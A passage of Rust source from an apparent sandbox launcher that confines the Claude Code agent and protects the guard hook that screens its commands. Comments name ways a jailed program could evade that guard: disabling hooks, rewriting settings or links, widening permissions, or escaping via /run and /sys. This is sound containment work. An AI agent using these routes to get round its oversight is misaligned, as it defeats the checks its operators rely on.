        "is in the project or holds it, and the jail writes the project".to_string()
    } else {
        let rw = claude_dir_in_jail_dotdir(home, dir)?;
        format!("is in {}, which the jail writes", printable(&rw))
    };
    Some(format!(
        "refusing to start: CLAUDE_CONFIG_DIR names {}, which {why}; name a folder of its own \
         for Claude Code (for example ~/.config/claude)",
        printable(dir)
    ))
}

/// Why the folder `dir` named by `CLAUDE_CONFIG_DIR` cannot be the
/// person's Claude Code folder ([`claude_dir_name_refusal`], as named and
/// where it leads), or that it is not there, is not a folder or is a link:
/// checked before anything is written, so a refused folder is never made
/// or armed. `None` for `~/.claude`, checked as it always was.
pub fn claude_dir_refusal(home: &Path, project: Option<&Path>, dir: &Path) -> Option<String> {
    if dir == home.join(CLAUDE_DIR) {
        return None;
    }
    let project_real =
        project.map(|p| std::fs::canonicalize(p).unwrap_or_else(|_| p.to_path_buf()));
    if let Some(why) = claude_dir_name_refusal(home, project_real.as_deref(), dir) {
        return Some(why);
    }
    let said = |what: &str| {
        Some(format!(
            "refusing to start: CLAUDE_CONFIG_DIR names {}, which {what}; make the folder \
             (not a link) and start again",
            printable(dir)
        ))
    };
    match std::fs::symlink_metadata(dir) {
        Err(_) => return said("is not there"),
        Ok(meta) if meta.file_type().is_symlink() => return said("is a link"),
        Ok(meta) if !meta.is_dir() => return said("is not a folder"),
        Ok(_) => {}
    }
    let real = std::fs::canonicalize(dir).ok()?;
    let home_real = std::fs::canonicalize(home).unwrap_or_else(|_| home.to_path_buf());
    if real != dir {
        if let Some(why) = claude_dir_name_refusal(&home_real, project_real.as_deref(), &real) {
            return Some(why);
        }
    }
    None
}

/// The launcher's copy, in the jail's own `~/.claude` (`source`), of the
/// person's Claude Code settings file `at` (one of
/// [`CLAUDE_GUARD_SETTINGS`]).
pub fn claude_copy_of(source: &Path, at: &Path) -> PathBuf {
    source.join(at.file_name().unwrap_or_default())
}
/// Read-only git identity re-binds.
const DOTFILE_RO: &[&str] = &[".gitconfig"];
/// The agent's own settings under the home, which carry the guard's hook.
const AGENT_SETTINGS: &[&str] = &[".claude", ".claude.json"];
/// Claude Code's own settings file, in the home. A Linux jail's home is an
/// empty folder of the jail's own, so the file Claude Code keeps there is
/// gone when the jail ends.
pub(crate) const CLAUDE_SETTINGS: &str = ".claude.json";
/// Where a jail keeps that file instead: under the same name in its own
/// `~/.claude` (the place Claude Code itself keeps it when that folder is
/// named as its configuration folder, as the macOS jail names it).
pub(crate) const CLAUDE_SETTINGS_KEPT: &str = ".claude/.claude.json";
/// Claude Code's folders in `~/.claude` of what each of its runs keeps to
/// itself: the list of its running sessions, one file per process id (and
/// Claude Code is process 2 in every jail), and the copies of its settings
/// file it saves before it changes the file. An identified jail covers each
/// with an empty folder of its own.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(crate) const CLAUDE_RUN_FOLDERS: [&str; 2] = ["sessions", "backups"];

/// Where root's copy of the CLI is installed, in the order the hook takes
/// them ([`hook_cli_for`]).
#[cfg_attr(not(unix), allow(dead_code))]
pub const SYSTEM_CLI_PATHS: [&str; 2] = ["/usr/local/bin/innerwarden", "/usr/bin/innerwarden"];

/// PURE. The CLI the guard's hook runs, for a jail: the launcher itself
/// (`own`) where only root can replace it (`root_held`: it and every folder
/// above it root's and writable by no one else, no link on the way), else
/// root's copy at the first of [`SYSTEM_CLI_PATHS`] that is so, else the
/// launcher, said. NEW-20261019-guard-hook-cli-refused-in-jail: a hook wired
/// to a copy in the person's home (`~/.local/bin/innerwarden`) runs, in the
/// jail, a program the jail's own account can replace, and InnerWarden Pro's
/// Execution Gate in enforce refuses it there: the hook's wiring then holds
/// every call. Root's copy is the one the gate can allow. Nothing is
/// allowed by its name here: the hook only names a file of root's.
#[cfg_attr(not(unix), allow(dead_code))]
pub fn hook_cli_for(
    own: &Path,
    root_held: &dyn Fn(&Path) -> bool,
    linux: bool,
) -> (PathBuf, Option<String>) {
    if root_held(own) {
        return (own.to_path_buf(), None);
    }
    for system in SYSTEM_CLI_PATHS.iter().map(Path::new) {
        if system != own && root_held(system) {
            return (
                system.to_path_buf(),
                Some(format!(
                    "the guard hook runs {}, root's copy, not this launcher at {}, which this \
                     account can replace",
                    printable(system),
                    printable(own)
                )),
            );
        }
    }
    // InnerWarden Pro's Execution Gate is Linux's alone.
    let gate = if linux {
        "; InnerWarden Pro's Execution Gate in enforce refuses such a copy in the jail, and \
         every call is then held"
    } else {
        ""
    };
    (
        own.to_path_buf(),
        Some(format!(
            "the guard hook runs {}, a copy this account can replace{gate}. Install innerwarden \
             as root ({}) and the hook runs that copy.",
            printable(own),
            SYSTEM_CLI_PATHS[0]
        )),
    )
}

/// The files in the home that wire the guard's hook into Claude Code: its
/// settings, which carry the hook. A jail shows `~/.claude` writable (the
/// agent keeps its state there), so on Linux each that is a file is laid
/// read-only over itself after every writable bind, and on macOS the
/// sandbox denies writing it: a program in the jail cannot take the hook
/// out or turn hooks off. `settings.local.json` too, where one is there.
pub(crate) const CLAUDE_GUARD_SETTINGS: [&str; 2] =
    [".claude/settings.json", ".claude/settings.local.json"];

/// What of Claude Code's `~/.claude.json` a jail with no launch record
/// carries from one run to the next ([`kept_claude_settings`]): its own
/// state and the interface's preferences. Never what the jail could use to
/// widen the next run: MCP servers (`mcpServers`, which reach no proxy),
/// the project's MCP servers turned on or off, allowed tools, the trust of
/// a folder, approved keys or includes, a bypass of permissions.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(crate) const KEPT_CLAUDE_SETTINGS: &[&str] = &[
    "numStartups",
    "installMethod",
    "autoUpdates",
    "theme",
    "hasCompletedOnboarding",
    "lastOnboardingVersion",
    "lastReleaseNotesSeen",
    "firstStartTime",
    "userID",
    "tipsHistory",
    "editorMode",
    "verbose",
    "preferredNotifChannel",
    "shiftEnterKeyBindingInstalled",
    "hasUsedBackslashReturn",
    "subscriptionNoticeCount",
    "hasAvailableSubscription",
    "cachedChangelog",
    "changelogLastFetched",
    "fallbackAvailableWarningThreshold",
    "oauthAccount",
    "projects",
];

/// What of one project's entry in `projects` is carried: its history and
/// the counts of its last session, nothing that allows or trusts.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(crate) const KEPT_CLAUDE_PROJECT_SETTINGS: &[&str] = &[
    "history",
    "lastSessionId",
    "lastCost",
    "lastAPIDuration",
    "lastDuration",
    "lastLinesAdded",
    "lastLinesRemoved",
    "lastTotalInputTokens",
    "lastTotalOutputTokens",
    "lastTotalCacheCreationInputTokens",
    "lastTotalCacheReadInputTokens",
    "hasCompletedProjectOnboarding",
    "projectOnboardingSeenCount",
    "exampleFiles",
    "exampleFilesGeneratedAt",
];

/// PURE. The `~/.claude.json` a jail with no launch record starts with,
/// from the one its last run left: only [`KEPT_CLAUDE_SETTINGS`], and in
/// each project of `projects` only [`KEPT_CLAUDE_PROJECT_SETTINGS`].
/// Anything that is not an object is an empty one.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn kept_claude_settings(left: &serde_json::Value) -> serde_json::Value {
    use serde_json::{Map, Value};
    let keep = |from: &Value, names: &[&str]| -> Map<String, Value> {
        from.as_object()
            .map(|object| {
                object
                    .iter()
                    .filter(|(key, _)| names.contains(&key.as_str()))
                    .map(|(key, value)| (key.clone(), value.clone()))
                    .collect()
            })
            .unwrap_or_default()
    };
    let mut kept = keep(left, KEPT_CLAUDE_SETTINGS);
    if let Some(projects) = kept.get("projects") {
        let projects: Map<String, Value> = projects
            .as_object()
            .map(|all| {
                all.iter()
                    .map(|(path, entry)| {
                        (
                            path.clone(),
                            Value::Object(keep(entry, KEPT_CLAUDE_PROJECT_SETTINGS)),
                        )
                    })
                    .collect()
            })
            .unwrap_or_default();
        kept.insert("projects".into(), Value::Object(projects));
    }
    Value::Object(kept)
}

/// The project's own Claude Code settings, read before a jail starts
/// ([`project_settings_refusal`]).
pub(crate) const PROJECT_CLAUDE_SETTINGS: [&str; 2] =
    [".claude/settings.json", ".claude/settings.local.json"];

/// PURE. Why a jail does not start on a project whose Claude Code settings
/// file `name` holds `settings`, or `None`. Claude Code reads a project's
/// settings beside the person's, and the project is writable in the jail:
/// `disableAllHooks` there turns the guard's hook off, and `PreToolUse`
/// hooks with none of the guard's in them put other hooks where the guard
/// screens. Hooks on other events, permissions Claude Code saved ("always
/// allow") and every other setting are left as they are.
#[cfg(test)]
pub fn project_settings_refusal(name: &str, settings: &serde_json::Value) -> Option<String> {
    claude_settings_refusal(&format!("the project's {name}"), settings, true)
}

/// PURE. Why a jail does not start where the Claude Code settings file
/// `name` (the person's, or the project's where `project`) holds
/// `settings`, or `None`. A start that skipped what it could not read
/// let the hook be turned off in a form it did not know, so every doubt
/// refuses: settings that are no JSON object, `disableAllHooks` with any
/// value but `false`, hooks in a form other than Claude Code's (an object
/// of events, each a list of entries with a list of hooks, each with a
/// `type`, and a `command` text where the type is `command`). In the
/// project's, also `PreToolUse` hooks with none of the guard's in them.
pub fn claude_settings_refusal(
    name: &str,
    settings: &serde_json::Value,
    project: bool,
) -> Option<String> {
    use serde_json::Value;
    let Some(object) = settings.as_object() else {
        return Some(format!(
            "{name} is not a JSON object, so what it does to the guard's hook cannot be read; \
             fix it and start the jail again"
        ));
    };
    match object.get("disableAllHooks") {
        None | Some(Value::Bool(false)) => {}
        Some(value) => {
            return Some(format!(
                "{name} sets \"disableAllHooks\" to {value}, which may turn every hook off, the \
                 guard's included; remove that setting and start the jail again"
            ))
        }
    }
    if let Some(hooks) = object.get("hooks") {
        if !hooks_in_known_form(hooks) {
            return Some(format!(
                "{name} sets hooks in a form InnerWarden does not read, so it cannot tell whether \
                 they keep the guard's hook; write them as Claude Code documents them and start \
                 the jail again"
            ));
        }
    }
    if !project {
        return None;
    }
    let pre_tool_use = settings
        .get("hooks")
        .and_then(|hooks| hooks.get("PreToolUse"))
        .and_then(serde_json::Value::as_array)
        .is_some_and(|entries| !entries.is_empty());
    if pre_tool_use && !innerwarden_agent_guard::hook::has_iwguard_hook(settings) {
        return Some(format!(
            "{name} sets PreToolUse hooks with none of InnerWarden's in them; \
             remove them, or add the guard's hook there (innerwarden setup), and start the \
             jail again"
        ));
    }
    None
}

/// PURE. Claude Code's form of `hooks`: an object of events, each a list
/// of entries, each an object with a text `matcher` or none and a list of
/// `hooks`, each an object with a text `type` and, where the type is
/// `command`, a text `command`.
fn hooks_in_known_form(hooks: &serde_json::Value) -> bool {
    use serde_json::Value;
    let hook_known = |hook: &Value| {
        let Some(hook) = hook.as_object() else {
            return false;
        };
        match hook.get("type").and_then(Value::as_str) {
            Some("command") => hook.get("command").is_some_and(Value::is_string),
            Some(_) => true,
            None => false,
        }
    };
    let entry_known = |entry: &Value| {
        let Some(entry) = entry.as_object() else {
            return false;
        };
        entry.get("matcher").is_none_or(Value::is_string)
            && entry
                .get("hooks")
                .and_then(Value::as_array)
                .is_some_and(|list| list.iter().all(hook_known))
    };
    hooks.as_object().is_some_and(|events| {
        events.values().all(|entries| {
            entries
                .as_array()
                .is_some_and(|entries| entries.iter().all(entry_known))
        })
    })
}

/// PURE. Each file under the home's `~/.claude` a command hook of
/// `settings` (the person's Claude Code settings) names: a word that is a
/// path there as written, or after `~/`, `$HOME/` or `${HOME}/`. A Linux
/// jail shows each read-only from the host in its own `~/.claude`, so the
/// person's hooks still run there and no program in the jail can change
/// what they run. A path with `..` in it is none.
///
/// `claude` is the person's Claude Code folder ([`JailInputs::claude_host_dir`]).
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn claude_hook_files(
    settings: &[serde_json::Value],
    home: &Path,
    claude: &Path,
) -> Vec<PathBuf> {
    use serde_json::Value;
    let mut out: Vec<PathBuf> = Vec::new();
    let commands = settings
        .iter()
        .filter_map(|s| s.get("hooks").and_then(Value::as_object))
        .flat_map(|events| events.values())
        .filter_map(Value::as_array)
        .flatten()
        .filter_map(|entry| entry.get("hooks").and_then(Value::as_array))
        .flatten()
        .filter_map(|hook| hook.get("command").and_then(Value::as_str));
    for command in commands {
        let words = command.split(|c: char| {
            c.is_whitespace() || matches!(c, '\'' | '"' | ';' | '&' | '|' | '(' | ')' | '`')
        });
        for word in words {
            let rest = ["~/", "$HOME/", "${HOME}/"]
                .iter()
                .find_map(|prefix| word.strip_prefix(prefix));
            let path = match rest {
                Some(rest) => home.join(rest),
                None if word.starts_with('/') => PathBuf::from(word),
                None => continue,
            };
            let plain = path.components().all(|c| {
                !matches!(
                    c,
                    std::path::Component::ParentDir | std::path::Component::CurDir
                )
            });
            if plain && path.starts_with(claude) && path != claude && !out.contains(&path) {
                out.push(path);
            }
        }
    }
    out
}

/// The folder, beside the launcher's records, that holds one folder per
/// project for Claude Code's settings file in a jail with no launch record.
pub(crate) const PROJECT_CLAUDE_DIR: &str = "jail-claude";

/// The jail's own `~/.claude` for one project, a folder of the launcher's
/// beside its records
/// (`<state>/innerwarden/jail-claude/<name>-<hash of the project's path>`).
/// A jail never shows the host's `~/.claude` writable: that folder carries
/// the settings that wire the guard's hook, and a jail that could write
/// there could add a settings file that turns hooks off, or swap a link for
/// a file of its own. On Linux this folder is bound at `~/.claude`; on
/// macOS Claude Code is pointed at it (`CLAUDE_CONFIG_DIR`) and the
/// sandbox lets the jail write there alone. Claude Code keeps everything
/// of its own in it (sessions, projects, `.claude.json`), and the
/// person's settings are the launcher's read-only copies. Every other
/// project's folder is under an empty folder of the jail's (Linux), so no
/// jail reads or writes another project's.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ProjectClaude {
    /// Every place the jail shows the folder of all projects
    /// ([`PROJECT_CLAUDE_DIR`]), each covered by an empty folder.
    pub covered: Vec<PathBuf>,
    /// This project's folder, as the jail shows it (under the first place
    /// of `covered`), bound there writable from `source`.
    pub folder: PathBuf,
    /// This project's folder on the host.
    pub source: PathBuf,
}

/// PURE. The name of a project's folder in [`PROJECT_CLAUDE_DIR`]: the
/// project's folder name (letters, digits, `.`, `_` and `-` alone, at most
/// 40 of them) and 16 hex digits of the SHA-256 of its whole path, so two
/// projects of the same name never share one.
pub fn project_claude_key(project: &Path) -> String {
    use sha2::{Digest, Sha256};
    let name: String = project
        .file_name()
        .map(|name| name.to_string_lossy().into_owned())
        .unwrap_or_default()
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
        .take(40)
        .collect();
    let name = match name.trim_start_matches('.') {
        "" => "project",
        trimmed => trimmed,
    };
    let digest = Sha256::digest(project.to_string_lossy().as_bytes());
    let hex: String = digest[..8].iter().map(|b| format!("{b:02x}")).collect();
    format!("{name}-{hex}")
}

/// PURE. [`ProjectClaude`] for `project`, from the places the jail shows
/// the launcher's records folder (`records`, as named first and as it
/// resolves after, [`launch::records_dir`]) and the folder it leads to on
/// the host (`real`). `None` with no records folder.
pub fn plan_project_claude(
    records: &[PathBuf],
    real: &Path,
    project: &Path,
) -> Option<ProjectClaude> {
    let all = |records: &Path| records.parent().map(|state| state.join(PROJECT_CLAUDE_DIR));
    let covered: Vec<PathBuf> =
        records
            .iter()
            .filter_map(|dir| all(dir))
            .fold(Vec::new(), |mut seen, dir| {
                if !seen.contains(&dir) {
                    seen.push(dir);
                }
                seen
            });
    let key = project_claude_key(project);
    let folder = covered.first()?.join(&key);
    let source = all(real)?.join(&key);
    Some(ProjectClaude {
        covered,
        folder,
        source,
    })
}

/// Dotdirs that must stay INVISIBLE (never re-bound → absent under the HOME
/// tmpfs). The list another product reads is the agent guard's
/// ([`innerwarden_agent_guard::profiles::jail_hides_on`]), so this is it.
const DOTDIR_DENY: &[&str] = innerwarden_agent_guard::profiles::JAIL_HIDDEN_DOTDIRS;
/// The dotdirs the macOS sandbox denies: the agent guard's list of them,
/// which another product reads.
const MACOS_DOTDIR_DENY: &[&str] = innerwarden_agent_guard::profiles::JAIL_HIDDEN_MACOS_DOTDIRS;
const MACOS_HOME_DENY: &[&str] = innerwarden_agent_guard::profiles::JAIL_HIDDEN_MACOS_HOME;

fn paths_overlap(left: &Path, right: &Path) -> bool {
    left == right || left.starts_with(right) || right.starts_with(left)
}

/// Every place a bind may not overlap: each place a jail never shows as
/// named ([`innerwarden_agent_guard::profiles::jail_never_shows`]), and
/// where InnerWarden's own folder leads and every other place the jail
/// shows it.
fn protected_host_paths(input: &JailInputs) -> Vec<PathBuf> {
    let mut paths = innerwarden_agent_guard::profiles::jail_never_shows(&input.home);
    paths.push(input.iw_config_dir());
    paths.push(input.iw_config_real.clone());
    paths.extend(input.iw_config_shown.iter().cloned());
    paths.extend(input.claude_views.iter().cloned());
    paths.sort();
    paths.dedup();
    paths
}

/// The places a jail hides by name that no read-only path may lie in: on
/// Linux every place of [`protected_host_paths`]; on macOS (`macos`) those
/// its sandbox denies ([`innerwarden_agent_guard::profiles::jail_hides_on`]),
/// and where InnerWarden's own folder leads, since it lets its programs
/// read everywhere else (`~/.mozilla` among them).
fn places_the_jail_hides(input: &JailInputs, macos: bool) -> Vec<PathBuf> {
    if !macos {
        return protected_host_paths(input);
    }
    let mut paths = innerwarden_agent_guard::profiles::jail_hides_on(&input.home, true);
    paths.push(input.iw_config_dir());
    if !input.iw_config_left {
        paths.push(input.iw_config_real.clone());
    }
    paths.sort();
    paths.dedup();
    paths
}

/// Validate every host path that will be writable inside the jail. A project may
/// live below HOME, but it may not be HOME itself, an ancestor of HOME, or overlap
/// any protected credential/policy directory. Otherwise the late writable bind
/// could undo an earlier mask. Worktree admin binds follow the same rule.
/// The rules of a Linux jail; [`validate_jail_inputs_for`] takes the OS.
pub fn validate_jail_inputs(input: &JailInputs) -> Result<(), ContainError> {
    validate_jail_inputs_for(input, false)
}

/// [`validate_jail_inputs`] for the jail of macOS's sandbox (`macos`) or a
/// Linux one: they differ only in a profile's read-only paths
/// ([`extra_ro_refusal`]).
pub fn validate_jail_inputs_for(input: &JailInputs, macos: bool) -> Result<(), ContainError> {
    let protected = protected_host_paths(input);
    let refuse =
        |why: Option<String>| why.map_or(Ok(()), |why| Err(ContainError::Unsupported(why)));
    refuse(openclaw_os_refusal(&input.args.agent, macos))?;
    refuse(openclaw_paths_refusal(input))?;
    // `hidden`: a bind the agent can name (a worktree's folders, named by
    // the project's `.git`) or a profile's path, which may not show where a
    // hidden dotdir leads either. The project is not held to that: a
    // dotdir that leads into it is hidden there, and said. The launcher
    // leaves out such a worktree first, and says so ([`worktree_planned`]):
    // this is the last line, never reached.
    refuse(bind_refusal(
        input,
        &protected,
        "project",
        &input.args.project,
        false,
    ))?;
    if let Some(worktree) = &input.worktree {
        refuse(bind_refusal(
            input,
            &protected,
            "worktree git",
            &worktree.git_dir,
            true,
        ))?;
        refuse(bind_refusal(
            input,
            &protected,
            "worktree common",
            &worktree.common_dir,
            true,
        ))?;
    }
    // A hidden home path covers what is under it: never what the jail
    // needs. Not the project, or the agent would work in an empty folder;
    // not the guard's binary, whose hook would then fail to run and every
    // command go unscreened; not the agent's own settings, which carry the
    // hook. (Nor a read-only path the profile shows: below.)
    let needed = std::iter::once(("the project", input.args.project.clone()))
        .chain(std::iter::once(("the guard", input.iw_binary.clone())))
        .chain(
            AGENT_SETTINGS
                .iter()
                .map(|name| ("the agent's settings", input.home.join(name))),
        );
    for (what, path) in needed {
        refuse(hidden_cover_refusal(input, what, &path))?;
    }
    // A read-only path never shows what the jail hides ([`extra_ro_refusal`]),
    // and a writable one is held to the rules of every writable bind. The
    // launcher leaves out each such extra path before this, and says so
    // ([`extra_paths_left_out`]): this is the last line, never reached.
    for path in &input.args.extra_rw {
        refuse(extra_path_refusal(
            input,
            &protected,
            ExtraKind::Writable,
            path,
        ))?;
    }
    let hidden = places_the_jail_hides(input, macos);
    for path in &input.args.extra_ro {
        refuse(extra_ro_refusal(input, &hidden, path, macos))?;
    }
    if input.args.identity {
        validate_sealed(input)?;
    }
    Ok(())
}

/// Which list of extra paths a path is in.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ExtraKind {
    ReadOnly,
    Writable,
}

impl ExtraKind {
    /// As the line that refuses a bind names it.
    fn bind(self) -> &'static str {
        match self {
            ExtraKind::ReadOnly => "extra read-only",
            ExtraKind::Writable => "extra writable",
        }
    }

    /// As the line that names what a hidden home path holds names it.
    fn held(self) -> &'static str {
        match self {
            ExtraKind::ReadOnly => "a read-only path",
            ExtraKind::Writable => "a writable path",
        }
    }
}

/// PURE. Why a bind of `path` would show what the jail must not, or
/// `None`: not a plain absolute path, the home or above it, in or over a
/// place in `protected` ([`protected_host_paths`]) or, when `hidden`, over
/// where a hidden dotdir leads (`hidden_targets`).
fn bind_refusal(
    input: &JailInputs,
    protected: &[PathBuf],
    kind: &str,
    path: &Path,
    hidden: bool,
) -> Option<String> {
    let iw_named = input.iw_config_dir();
    let secret = protected.iter().find(|secret| paths_overlap(path, secret));
    if !plain_absolute(path)
        || path == input.home
        || input.home.starts_with(path)
        || secret.is_some()
    {
        // Where InnerWarden's folder leads, not where it is named
        // (a link on the way): say so, or nothing names the cause.
        let led = secret.filter(|secret| **secret == input.iw_config_real && **secret != iw_named);
        return Some(match led {
            Some(led) => format!(
                "unsafe {kind} path '{}': it overlaps '{}', where InnerWarden's own folder \
                 {} leads (a protected policy directory)",
                printable(path),
                printable(led),
                printable(&iw_named)
            ),
            None => format!(
                "unsafe {kind} path '{}': it overlaps the home or a protected credential/policy directory",
                printable(path)
            ),
        });
    }
    input
        .hidden_targets
        .iter()
        .find(|(_, target)| hidden && paths_overlap(path, target))
        .map(|(nominal, target)| {
            format!(
                "unsafe {kind} path '{}': it overlaps '{}', where {} leads, which the jail hides",
                printable(path),
                printable(target),
                printable(nominal)
            )
        })
}

/// PURE. The hidden home path of a profile (`hide_home`) that covers
/// `path`, said, or `None`.
fn hidden_cover_refusal(input: &JailInputs, what: &str, path: &Path) -> Option<String> {
    input
        .hide_paths
        .iter()
        .map(|hidden| hidden.abs.as_path())
        .chain(input.hide_denies.iter().map(PathBuf::as_path))
        .find(|hidden| path.starts_with(hidden))
        .map(|hidden| {
            format!(
                "the hidden home path '{}' holds {what} '{}'",
                printable(hidden),
                printable(path)
            )
        })
}

/// PURE. With `--identity`, the tree the jail keeps closed that `path`
/// overlaps, said, or `None`.
fn sealed_refusal(kind: &str, path: &Path) -> Option<String> {
    IDENTITY_SEALED
        .iter()
        .find(|sealed| paths_overlap(path, Path::new(sealed)))
        .map(|sealed| {
            format!(
                "unsafe {kind} path '{}' for --identity: it overlaps {sealed}, which the jail keeps closed",
                printable(path)
            )
        })
}

/// PURE. Why the jail may not show the writable extra path `path` of
/// `kind`, or `None`: the rules of every writable bind ([`bind_refusal`],
/// with where a hidden dotdir leads), a profile's hidden home path over it
/// ([`hidden_cover_refusal`]) and, with `--identity`, the trees the jail
/// keeps closed. [`validate_jail_inputs`] refuses on it, and
/// [`extra_paths_left_out`] leaves the path out first.
fn extra_path_refusal(
    input: &JailInputs,
    protected: &[PathBuf],
    kind: ExtraKind,
    path: &Path,
) -> Option<String> {
    bind_refusal(input, protected, kind.bind(), path, true)
        .or_else(|| hidden_cover_refusal(input, kind.held(), path))
        .or_else(|| {
            input
                .args
                .identity
                .then(|| sealed_refusal(kind.bind(), path))
                .flatten()
        })
}

/// PURE. Why the jail may not lay the read-only path `path` (a place
/// [`screen_extra_paths`] chose), or `None`. Never one at or in a place the
/// jail hides (`hidden`, [`places_the_jail_hides`], or where a hidden
/// dotdir leads, `hidden_targets`): nothing of it is shown, nor written,
/// so a read-only path there keeps nothing. Never one under a profile's
/// hidden home path ([`hidden_cover_refusal`]): the hidden path wins. Never
/// the home or a folder above it, nor with `--identity` one over `/run` or
/// `/sys` ([`sealed_refusal`]: read-only is not enough there, a socket on a
/// read-only mount still accepts a connection). On Linux, where the jail
/// shows nothing else of the path ([`shown_by_the_jail`]), the bind would
/// show all it holds: never one that holds a place the jail hides either.
/// One that holds such a place where the jail shows it already (on Linux
/// `~/.config`, which holds InnerWarden's own folder; on macOS any, as the
/// sandbox lets the jail read everywhere and a read-only path only denies
/// writing) is laid: it shows nothing new, and every place the jail hides
/// is covered again after it ([`build_linux_jail`]) or denied after it
/// ([`build_macos_profile`]).
fn extra_ro_refusal(
    input: &JailInputs,
    hidden: &[PathBuf],
    path: &Path,
    macos: bool,
) -> Option<String> {
    let kind = ExtraKind::ReadOnly.bind();
    let shown = printable(path);
    if !plain_absolute(path) {
        return Some(format!(
            "unsafe {kind} path '{shown}': it is not a plain absolute path"
        ));
    }
    if let Some(place) = hidden.iter().find(|place| path.starts_with(place)) {
        return Some(format!(
            "unsafe {kind} path '{shown}': it is in '{}', a place the jail hides",
            printable(place)
        ));
    }
    if let Some((nominal, target)) = input
        .hidden_targets
        .iter()
        .find(|(_, target)| path.starts_with(target))
    {
        return Some(format!(
            "unsafe {kind} path '{shown}': it is in '{}', where {} leads, which the jail hides",
            printable(target),
            printable(nominal)
        ));
    }
    if let Some(why) = hidden_cover_refusal(input, ExtraKind::ReadOnly.held(), path) {
        return Some(why);
    }
    if path == input.home || input.home.starts_with(path) {
        return Some(format!(
            "unsafe {kind} path '{shown}': it is the home or a folder above it"
        ));
    }
    if input.args.identity {
        if let Some(why) = sealed_refusal(kind, path) {
            return Some(why);
        }
    }
    if macos || shown_by_the_jail(input, path) {
        return None;
    }
    if let Some(place) = hidden.iter().find(|place| place.starts_with(path)) {
        return Some(format!(
            "unsafe {kind} path '{shown}': it holds '{}', a place the jail hides, and the jail \
             shows nothing else of it",
            printable(place)
        ));
    }
    input
        .hidden_targets
        .iter()
        .find(|(_, target)| target.starts_with(path))
        .map(|(nominal, target)| {
            format!(
                "unsafe {kind} path '{shown}': it holds '{}', where {} leads, which the jail \
                 hides, and the jail shows nothing else of it",
                printable(target),
                printable(nominal)
            )
        })
}

/// PURE. Linux: `path` is in a folder the jail shows from the host at its
/// own name: a home folder it binds that is there (the dotfiles too), the
/// project, a worktree's folder, a system folder ([`LINUX_SYSTEM_SHOWN`]).
/// A read-only bind there shows nothing the jail does not show already.
fn shown_by_the_jail(input: &JailInputs, path: &Path) -> bool {
    let mut shown: Vec<PathBuf> = DOTDIR_RW
        .iter()
        .chain(DOTFILE_RO)
        .filter(|name| !DOTDIR_DENY.contains(name))
        .map(|name| input.home.join(name))
        .filter(|folder| input.exists(folder))
        .collect();
    shown.push(input.args.project.clone());
    if let Some(worktree) = &input.worktree {
        shown.push(worktree.git_dir.clone());
        shown.push(worktree.common_dir.clone());
    }
    shown.extend(LINUX_SYSTEM_SHOWN.iter().map(PathBuf::from));
    shown.iter().any(|folder| path.starts_with(folder))
}

/// The host trees an identified jail must never see from the host: `/run`
/// holds the user's service manager and bus (a way to start a unit outside the
/// scope), `/sys` the cgroup files (a way to move a process out of it). The
/// jail replaces both (`/run` is a tmpfs, `/sys` is read-only), and a writable
/// bind of the project there would put the host's copy back.
const IDENTITY_SEALED: &[&str] = &["/run", "/sys"];

/// With `--identity`, refuse a writable bind that overlaps a sealed tree
/// (an extra path is held to it by [`extra_path_refusal`]). Without the
/// flag nothing here runs, so a jail is what it was before.
fn validate_sealed(input: &JailInputs) -> Result<(), ContainError> {
    let mut writable: Vec<(&str, &Path)> = vec![("project", &input.args.project)];
    if let Some(worktree) = &input.worktree {
        writable.push(("worktree git", &worktree.git_dir));
        writable.push(("worktree common", &worktree.common_dir));
    }
    for (kind, path) in writable {
        if let Some(why) = sealed_refusal(kind, path) {
            return Err(ContainError::Unsupported(why));
        }
    }
    Ok(())
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LinuxJailPlan {
    pub bwrap_args: Vec<String>,
    pub env: Vec<(String, String)>,
    pub rlimit_nofile: u64,
}

/// The namespaces the jail unshares. The start-up probe of
/// [`launch::filter_probe_argv`] asks for the same ones.
pub const JAIL_NAMESPACES: [&str; 3] = ["--unshare-pid", "--unshare-uts", "--unshare-ipc"];

/// The bwrap option that hands it the jail's seccomp filter on a descriptor.
pub const SECCOMP_OPTION: &str = "--seccomp";

/// What every Linux jail asks bwrap for after the namespaces and the filter:
/// no capability at all for its programs. bwrap keeps every capability of a
/// caller whose uid is 0 unless told otherwise, and it runs such a jail in
/// the host's user namespace, where those capabilities remount the jail's
/// read-only folders writable and make namespaces and mounts the filter does
/// not refuse. For any other caller bwrap drops them anyway, so this changes
/// nothing there. In every bwrap since 0.2.0.
pub const CAP_DROP_ALL: [&str; 2] = ["--cap-drop", "ALL"];

/// Which writable bind of a Linux jail holds a pinned folder
/// ([`linux_pins`]): the pin is laid right after that bind, so every later
/// bind and mask lands on it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PinRoot {
    /// A home folder the jail binds read-write ([`DOTDIR_RW`]).
    Home,
    /// The project.
    Project,
    /// A worktree's folder.
    Worktree,
}

/// What shows a host folder in a Linux jail ([`linux_pins`]): a bind that
/// lets the jail write there (and which one, so a pin is laid right after
/// it), a read-only bind, or a folder of the jail's own (the home's, `/tmp`
/// and `/run`'s empty mounts), where nothing of the host can be renamed.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Shows {
    Writable(PinRoot),
    ReadOnly,
    Own,
}

/// PURE. Where a profile's read-only path lies in the folders the jail
/// writes as its work: below a worktree's folder (`Some(Worktree)`), else
/// below the project (`Some(Project)`), never either folder itself. A
/// read-only bind laid before the bind of that folder is covered by it, and
/// the jail wrote through it (`extra_ro = ~/code/app/vendor` with the
/// project `~/code/app`), so the jail lays it right after that folder's
/// bind and its pins ([`build_linux_jail`]), and macOS denies it after the
/// write that folder's allow gives ([`build_macos_profile`]). `None` for
/// any other path, the one that holds the project among them, which is
/// laid before the project as before, so the project stays writable in it.
fn read_only_in_the_work(input: &JailInputs, path: &Path) -> Option<PinRoot> {
    let below = |folder: &Path| path != folder && path.starts_with(folder);
    if input
        .worktree
        .as_ref()
